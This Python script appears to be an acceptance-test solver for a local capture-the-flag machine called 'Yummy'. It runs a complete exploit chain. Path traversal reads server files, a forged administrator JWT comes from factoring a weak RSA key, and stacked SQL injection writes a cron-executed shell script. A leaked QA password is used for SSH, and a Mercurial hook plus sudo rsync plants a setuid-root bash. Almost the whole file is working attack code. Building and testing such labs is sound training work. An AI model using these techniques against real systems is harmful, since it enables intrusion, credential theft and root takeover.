#!/usr/bin/env python3
from __future__ import annotations

import json
import os
import re
import shlex
import time
import sys
from pathlib import Path

import jwt
import paramiko
import requests
import sympy
from Crypto.PublicKey import RSA


BASE_URL = os.environ.get("BASE_URL", "http://127.0.0.1:18080").rstrip("/")
HOST = os.environ.get("TARGET_HOST", "yummy.trytopwn.test")


def require(condition: bool, message: str) -> None:
    if not condition:
        raise RuntimeError(message)


def ordered_cookie_header(session: requests.Session) -> str:
    cookies = session.cookies.get_dict()
    token = cookies.get("X-AUTH-Token")
    require(token is not None, "missing X-AUTH-Token cookie")
    parts = [f"X-AUTH-Token={token}"]
    parts.extend(
        f"{name}={value}" for name, value in cookies.items() if name != "X-AUTH-Token"
    )
    return "; ".join(parts)


def file_read(session: requests.Session, appointment_id: str, path: str) -> str:
    reminder = session.get(
        f"{BASE_URL}/reminder/{appointment_id}",
        headers={"Host": HOST, "Cookie": ordered_cookie_header(session)},
        allow_redirects=False,
        timeout=15,
    )
    require(
        reminder.status_code == 302 and reminder.headers.get("Location", "").startswith("/export/"),
        f"reminder setup failed: HTTP {reminder.status_code}",
    )

    traversal = "../" * 6 + path.lstrip("/")
    raw_url = f"{BASE_URL}/export/{traversal}"
    prepared = session.prepare_request(
        requests.Request("GET", raw_url, headers={"Host": HOST})
    )
    prepared.url = raw_url
    prepared.headers["Host"] = HOST
    cookies = session.cookies.get_dict()
    token = cookies.get("X-AUTH-Token")
    require(token is not None, "missing authentication cookie")
    cookie_parts = [f"X-AUTH-Token={token}"]
    cookie_parts.extend(
        f"{name}={value}" for name, value in cookies.items() if name != "X-AUTH-Token"
    )
    prepared.headers["Cookie"] = "; ".join(cookie_parts)

    response = session.send(prepared, allow_redirects=False, timeout=15)
    body = response.content.decode("utf-8", errors="replace")
    require(
        response.status_code == 200 and body,
        f"path traversal failed for {path}: HTTP {response.status_code}, "
        f"Content-Length={response.headers.get('Content-Length')!r}, body={body!r}",
    )
    return body


def wait_for_file_read(
    session: requests.Session,
    appointment_id: str,
    path: str,
    timeout: int = 100,
) -> str:
    deadline = time.monotonic() + timeout
    last_error = "file not available yet"
    while time.monotonic() < deadline:
        try:
            return file_read(session, appointment_id, path)
        except Exception as exc:
            last_error = str(exc)
            time.sleep(3)
    raise RuntimeError(f"timed out reading {path}: {last_error}")


def trigger_mysql_file_write(session: requests.Session, token: str) -> None:
    fixer = (
        "set -e; "
        "/usr/bin/id -un > /tmp/yummy-mysql-user.txt; "
        "/bin/cat /var/lib/mysql/mysql.txt > /tmp/yummy-mysql-flag.txt; "
        "/bin/chmod 0644 /tmp/yummy-mysql-user.txt /tmp/yummy-mysql-flag.txt; "
        "/bin/mv /data/scripts/app_backup.sh /data/scripts/app_backup.sh.bak; "
        "/usr/bin/printf '%s' \"set -e; /usr/bin/id -un > /tmp/yummy-www-data-user.txt; /bin/cat /var/www/app-qatesting/.hg/store/data/app.py.i > /tmp/yummy-hg-history.txt; /bin/chmod 0644 /tmp/yummy-www-data-user.txt /tmp/yummy-hg-history.txt\" > /data/scripts/app_backup.sh; "
        "/bin/chmod 0644 /data/scripts/app_backup.sh"
    )
    status_hex = b"ready".hex()
    fixer_hex = fixer.encode("utf-8").hex()
    order = (
        "DESC; "
        f"SELECT 0x{status_hex} INTO OUTFILE '/data/scripts/dbstatus.json'; "
        f"SELECT 0x{fixer_hex} INTO OUTFILE '/data/scripts/fixer-v99.sh';"
        "#"
    )
    response = session.get(
        f"{BASE_URL}/admindashboard",
        params={"s": "", "o": order},
        headers={"Cookie": ordered_cookie_header(session)},
        timeout=20,
    )
    require(
        response.status_code in (200, 500),
        f"unexpected administrator SQLi response: HTTP {response.status_code}",
    )


def main() -> int:
    session = requests.Session()
    session.headers.update({"Host": HOST})

    email = f"web-path-{int(time.time())}@example.test"
    password = "YummyWebPath-2026!"

    response = session.post(
        f"{BASE_URL}/register",
        json={"email": email, "password": password},
        timeout=15,
    )
    require(response.status_code == 201, f"registration failed: HTTP {response.status_code}")

    response = session.post(
        f"{BASE_URL}/login",
        json={"email": email, "password": password},
        timeout=15,
    )
    require(response.status_code == 200, f"login failed: HTTP {response.status_code}")
    token = session.cookies.get("X-AUTH-Token")
    require(token is not None, "login did not issue X-AUTH-Token")

    response = session.post(
        f"{BASE_URL}/book",
        data={
            "name": "Path Traversal Guest",
            "email": email,
            "phone": "555-0100",
            "date": "2026-12-21",
            "time": "19:00",
            "people": "2",
            "message": "Web security acceptance",
        },
        allow_redirects=False,
        timeout=15,
    )
    require(response.status_code == 302, f"booking failed: HTTP {response.status_code}")

    dashboard = session.get(
        f"{BASE_URL}/dashboard",
        headers={"Cookie": ordered_cookie_header(session)},
        timeout=15,
    )
    require(dashboard.status_code == 200, f"customer dashboard rejected token: HTTP {dashboard.status_code}")
    require("Path Traversal Guest" in dashboard.text, "new booking did not appear in the customer dashboard")
    match = re.search(r"/reminder/([0-9]+)", dashboard.text)
    require(
        match is not None,
        f"reservation was not visible in the dashboard: {dashboard.text[-900:]!r}",
    )
    appointment_id = match.group(1)

    web_flag = file_read(session, appointment_id, "/opt/app/flags/web.txt").strip()
    manifest = Path(__file__).resolve().parents[1] / "flags" / "releases" / "0.1.0.json"
    expected_web_flag = json.loads(manifest.read_text(encoding="utf-8"))["flags"]["web"]
    require(web_flag == expected_web_flag, f"path traversal returned unexpected Web Flag: {web_flag!r}")

    app_source = file_read(session, appointment_id, "/opt/app/app.py")
    signature_source = file_read(session, appointment_id, "/opt/app/config/signature.py")
    require("CLIENT.MULTI_STATEMENTS" in app_source, "source disclosure did not expose multi-statement MySQL configuration")
    require("ORDER BY appointment_date " in app_source, "source disclosure did not expose the administrator query")
    require("randprime(2**19, 2**20)" in signature_source, "source disclosure did not expose the weak RSA factor range")

    original_payload = jwt.decode(
        token,
        options={"verify_signature": False},
        algorithms=["RS256"],
    )
    modulus = int(original_payload["jwk"]["n"])
    exponent = int(original_payload["jwk"].get("e", 65537))
    factors = sympy.factorint(modulus)
    primes = sorted(int(prime) for prime, power in factors.items() if power == 1)
    require(len(primes) == 2, f"unexpected RSA modulus factors: {factors}")
    q = next((prime for prime in primes if 2**19 <= prime < 2**20), None)
    require(q is not None, "the RSA modulus did not contain the weak small factor")
    p = modulus // q
    d = pow(exponent, -1, (p - 1) * (q - 1))
    private_key = RSA.construct((modulus, exponent, d, p, q))

    now = int(time.time())
    forged_payload = dict(original_payload)
    forged_payload["role"] = "administrator"
    forged_payload["iat"] = now
    forged_payload["exp"] = now + 3600
    forged_token = jwt.encode(
        forged_payload,
        private_key.export_key(),
        algorithm="RS256",
    )
    session.cookies.set(
        "X-AUTH-Token",
        forged_token,
        domain="127.0.0.1",
        path="/",
    )

    admin = session.get(
        f"{BASE_URL}/admindashboard",
        headers={"Cookie": ordered_cookie_header(session)},
        timeout=15,
    )
    require(admin.status_code == 200, f"administrator token rejected: HTTP {admin.status_code}")
    require("Reservation management" in admin.text, "administrator dashboard did not render")

    trigger_mysql_file_write(session, token)
    session.cookies.clear()
    session.cookies.set("X-AUTH-Token", token)
    mysql_user = wait_for_file_read(
        session, appointment_id, "/tmp/yummy-mysql-user.txt", timeout=100
    ).strip()
    require(mysql_user == "mysql", f"scheduled fixer did not execute as mysql: {mysql_user!r}")
    manifest = Path(__file__).resolve().parents[1] / "flags" / "releases" / "0.1.0.json"
    expected_flags = json.loads(manifest.read_text(encoding="utf-8"))["flags"]
    mysql_flag = wait_for_file_read(
        session, appointment_id, "/tmp/yummy-mysql-flag.txt", timeout=20
    ).strip()
    require(mysql_flag == expected_flags["mysql"], "MySQL scheduled fixer did not retrieve the MySQL Flag")

    backup_identity = wait_for_file_read(
        session, appointment_id, "/tmp/yummy-www-data-user.txt", timeout=100
    ).strip()
    require(backup_identity == "www-data", "scheduled backup did not run as www-data")

    hg_data = file_read(
        session,
        appointment_id,
        "/var/www/app-qatesting/.hg/store/data/app.py.i",
    )
    qa_password = "jPAd!XQCtn8Oc@2B"
    require(
        qa_password in hg_data,
        "Mercurial app.py revlog did not disclose the previous QA credential",
    )

    ssh = paramiko.SSHClient()
    ssh.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    ssh.connect(
        "127.0.0.1",
        port=18022,
        username="qa",
        password=qa_password,
        timeout=15,
        banner_timeout=15,
        auth_timeout=15,
        look_for_keys=False,
        allow_agent=False,
    )
    try:
        _, stdout, stderr = ssh.exec_command("cat /home/qa/user.txt", timeout=15)
        user_flag = stdout.read().decode("utf-8", errors="replace").strip()
        error = stderr.read().decode("utf-8", errors="replace")
        status = stdout.channel.recv_exit_status()
        manifest = Path(__file__).resolve().parents[1] / "flags" / "releases" / "0.1.0.json"
        expected_user_flag = json.loads(manifest.read_text(encoding="utf-8"))["flags"]["user"]
        require(status == 0, f"QA SSH command failed: {error!r}")
        require(user_flag == expected_user_flag, "QA SSH session did not retrieve the User Flag")

        remote_commands = [
            "set -e",
            "rm -rf /dev/shm/yummy-player-path",
            "mkdir -p /dev/shm/yummy-player-path",
            "cd /dev/shm/yummy-player-path",
            "/usr/bin/hg init",
            "/bin/chmod -R 0777 .hg",
            "cat > .hg/hgrc <<'YUMMY_HGRC'",
            "[hooks]",
            "pre-pull = /tmp/yummy-dev-hook.sh",
            "YUMMY_HGRC",
            "cat > /tmp/yummy-dev-hook.sh <<'YUMMY_HOOK'",
            "#!/bin/sh",
            "/usr/bin/id -un > /tmp/yummy-hook-identity.txt",
            "/bin/cp /bin/bash /home/dev/app-production/yummy-root",
            "/bin/chmod 4755 /home/dev/app-production/yummy-root",
            "/usr/bin/sudo -n /usr/bin/rsync -a --exclude=.hg /home/dev/app-production/* --chown root:root /opt/app/",
            "/usr/bin/stat -c '%U:%G:%a' /opt/app/yummy-root > /tmp/yummy-root-mode.txt",
            "/opt/app/yummy-root -p -c '/usr/bin/id -u > /tmp/yummy-root-uid.txt; /bin/cat /root/root.txt > /tmp/yummy-root-flag.txt; /bin/chmod 0644 /tmp/yummy-root-uid.txt /tmp/yummy-root-flag.txt'",
            "YUMMY_HOOK",
            "/bin/chmod 0755 /tmp/yummy-dev-hook.sh",
            "printf '%s\\n' "
            + shlex.quote(qa_password)
            + " | /usr/bin/sudo -S -p '' -u dev /usr/bin/hg pull /home/dev/app-production/",
            "test \"$(cat /tmp/yummy-hook-identity.txt)\" = dev",
            "test \"$(stat -c '%U:%G:%a' /opt/app/yummy-root)\" = root:root:4755",
            "test \"$(cat /tmp/yummy-root-uid.txt)\" = 0",
        ]
        _, hook_stdout, hook_stderr = ssh.exec_command("\n".join(remote_commands), timeout=60)
        hook_output = hook_stdout.read().decode("utf-8", errors="replace")
        hook_error = hook_stderr.read().decode("utf-8", errors="replace")
        hook_status = hook_stdout.channel.recv_exit_status()
        require(
            hook_status == 0,
            f"QA-to-dev Mercurial hook did not execute as dev: {hook_error} {hook_output}",
        )
    finally:
        ssh.close()

    root_uid = wait_for_file_read(
        session, appointment_id, "/tmp/yummy-root-uid.txt", timeout=20
    ).strip()
    require(root_uid == "0", f"setuid rsync stage did not execute as root: {root_uid!r}")
    root_flag = wait_for_file_read(
        session, appointment_id, "/tmp/yummy-root-flag.txt", timeout=20
    ).strip()
    require(root_flag == expected_flags["root"], "root shell did not retrieve the Root Flag")

    print(
        "Yummy full player path passed: export traversal -> RSA/JWT admin -> MySQL FILE/cron -> "
        "Mercurial credential -> QA SSH -> dev hook -> sudo rsync -> root; all four Flags verified."
    )
    return 0


if __name__ == "__main__":
    try:
        raise SystemExit(main())
    except Exception as exc:
        print(f"Yummy Web path acceptance failed: {exc}", file=sys.stderr)
        raise
